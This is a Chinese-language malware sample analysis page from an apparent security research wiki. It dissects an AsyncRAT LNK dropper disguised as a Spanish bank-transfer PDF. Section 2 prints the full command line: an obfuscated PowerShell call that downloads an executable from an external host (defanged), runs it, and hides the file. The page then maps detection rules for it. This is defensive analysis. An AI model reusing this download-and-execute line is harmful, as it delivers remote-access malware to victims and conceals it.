---
type: sample-analysis
title: "Windows 2026-11 AsyncRAT 西班牙语银行转账诱饵 Transferencia_231162026.pdff.lnk（启动 Edge 掩护 + 混写 PowErshElL 下载隐藏可执行体实样）"
track: "高危权限诱导"
platform: "Windows"
family: "AsyncRAT-Transfer-LNK"
sha256: "21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305"
sample_date: "2026-11-24"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/21f0a1326abec042/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.zip"
parent_page: "[事件] AsyncRAT滥用TryCloudflare临时隧道与假税务发票远控窃密.md"
attack_surface: ["Windows-LNK-PowerShell-Dropper", "Windows-RAT-Delivery"]
coercion_mechanisms: ["spanish-bank-wire-transfer-pdf-double-extension-lure"]
evasion_techniques: ["mixed-case-powershell-and-hidden-flag", "msedge-visual-distraction-launch", "file-hidden-attribute-self-cloaking"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-11 AsyncRAT 西班牙语银行转账诱饵 Transferencia_231162026.pdff.lnk（启动 Edge 掩护 + 混写 PowErshElL 下载隐藏可执行体实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`AsyncRAT-Transfer-LNK` | 关联事件页：[[[事件] AsyncRAT滥用TryCloudflare临时隧道与假税务发票远控窃密]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305` |
| **归档 SHA-256（MalwareBazaar）** | `21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305` |
| **原始样本名 / 格式 / 体积** | `Transferencia_231162026.pdff.lnk` / `lnk` / `2,426` bytes |
| **捕获时间 / 家族标签** | `2026-11-24` / `AsyncRAT` |
| **本地解压样本路径（永久留存）** | [21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/21f0a1326abec042/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk) |
| **本地原始加密归档（永久留存）** | [21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-11-24 实时捕获的 **`AsyncRAT` 西班牙语银行汇款水单诱饵 `Transferencia_231162026.pdff.lnk`**（2,426 字节，采用 Edge PDF 图标）。目标命令行使用大小写混写 `PowErshElL.exe -ExecutionPolicy Bypass -WindowStyle HiDdEN`，执行瞬间先弹出 `msedge.exe` 分散注意力，同步通过 `Net.WebClient.DownloadFile` 从 `hxxps://www[.]bagsrad[.]com/.../contentual[.]exe` 下载落地 `kohjgn.exe`，立刻启动运行并执行 **`(get-item 'kohjgn.exe').Attributes += 'HidDen'`** 将载荷文件设为系统隐藏属性以躲避受害者人工检查！

### 实测字节级取证证据
- 完整 LNK 命令行实证：`PowErshElL[.]exe -ExecutionPolicy Bypass -WindowStyle HiDdEN ... msedge[.]exe;(new-object System.Net.WebClient).DownloadFile('hxxps://www[.]bagsrad[.]com/.../contentual[.]exe','kohjgn[.]exe');./'kohjgn[.]exe';(get-item 'kohjgn[.]exe').Attributes += 'HidDen'`。

## 3. 端到端诱骗与执行链条

发送西班牙语转账单 `Transferencia_231162026.pdff.lnk` -> 双击拉起 Edge 掩人耳目 -> 隐藏 PowerShell 下载运行 `kohjgn.exe` 并自动隐藏文件属性 -> 植入 `AsyncRAT` 全面控制终端。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.lnk` 命令行不区分大小写识别 `DownloadFile` + 执行 + `.Attributes += 'Hidden'` 100% 静态判黑；`HSDR` 阻断 `powershell.exe` 从外网直接下载运行新 EXE 并篡改隐藏属性。
